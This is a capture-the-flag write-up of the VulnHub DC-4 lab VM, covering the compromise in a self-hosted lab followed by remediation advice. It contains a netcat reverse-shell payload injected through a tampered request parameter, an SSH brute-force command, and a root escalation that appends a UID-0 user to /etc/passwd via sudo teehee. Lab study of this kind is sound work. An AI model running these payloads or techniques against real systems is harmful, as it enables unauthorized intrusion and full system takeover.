# DC-4

| Field | Value |
|-------|-------|
| **Source** | VulnHub |
| **OS** | Linux |
| **Difficulty** | Medium |
| **Date Solved** | 2026-12-13 |
| **Techniques** | Enumeration, Brute Force, Command Injection, Reverse Shell, Privilege Escalation |
| **Tools** | nmap, hydra, Burp Suite, netcat |

## Summary

*DC-4 (VulnHub, by DCAU) is a single-flag Linux box (Debian 9, nginx) with only SSH and HTTP open. The web root is a login for a small admin "command" panel; I brute-force the admin password (happy) with Burp Intruder — hydra chokes on the login's 302 redirect. The panel runs fixed system commands as www-data, but the command is taken from a request parameter, so I tamper it in Burp into a netcat reverse shell. From there it's lateral movement: jim's home has a backup password list that still matches his own SSH password, jim's mailbox leaks charles's password, and charles may run teehee as root via sudo — which I use to append a UID-0 user to /etc/passwd and become root.*

## Target & scope

- **Platform / source:** VulnHub — DC-4 (DCAU) (VirtualBox VM)
- **Target:** 192.168.56.109 (host-only network)
- **Exposed services:** SSH 22 (OpenSSH 7.4p1), HTTP 80 (nginx 1.15.10)
- **Authorization:** self-hosted lab VM on my own network

## Enumeration

Just two ports: **22** (OpenSSH 7.4p1) and **80** (nginx 1.15.10). The web root is a login form.

## Findings

1. **Weak, unthrottled admin login.**
2. **Command injection via parameter tampering.**
3. **Password backup left on disk.**
4. **Credentials leaked in mail.**
5. **sudo teehee (NOPASSWD)** — writes to any file → root via `/etc/passwd`.

## Exploitation

### 1. Brute-force the admin login

hydra's `http-post-form` couldn't handle the 302 redirect — switched to **Burp Intruder**:

```txt
admin : happy
```

### 2. Command panel → reverse shell

Tampered the `radio` parameter:

```txt
radio=nc+192.168.56.1+4444+-e+/bin/sh&submit=Run
```

### 3. Lateral move to jim

```bash
hydra -l jim -P old-passwords.bak ssh://192.168.56.109
# [22][ssh] login: jim   password: jibril04
```

### 4. Lateral move to charles (leaked in mail)

```txt
# /var/mail/jim
From: Charles
Password is:  ^xHhA&hvim0y
```

## Privilege escalation — sudo teehee → /etc/passwd

```bash
sudo -l
# (root) NOPASSWD: /usr/bin/teehee
```

```bash
openssl passwd -1 -salt "tester" "1234"
# $1$tester$5JEg1hdSLvyP2Y8vg8HDb1

echo 'tester:$1$tester$5JEg1hdSLvyP2Y8vg8HDb1:0:0:root:/root:/bin/bash' | sudo teehee -a /etc/passwd
su tester        # password: 1234
id
# uid=0(root) gid=0(root)
```

## Proof / flags

```bash
cat /root/flag.txt
```

## Remediation

- **Harden the login — High.** Add rate-limiting / lockout and MFA.
- **Fix the command panel — Critical.** Never pass user-controlled values to a shell.
- **No password backups on disk — High.**
- **No credentials in cleartext mail — High.**
- **Remove sudo teehee — Critical.** File-writing via sudo = root.

## Lessons & what I looked up

- **Reliance this box:** Hint used.
- **Biggest learnings:** (1) hydra can't handle 302 redirects — use Burp Intruder; (2) always loot home directories and `/var/mail`; (3) any sudo-allowed binary that writes files is root via `/etc/passwd`.

> **sudo-binary abuse** keeps paying off — `teehee` here, `git` on DC-2, `ht` on Kioptrix 3.

---

Related: Playbook: Web App Recon & Credential Testing · Concept: Shells (Bind, Reverse & Listeners)
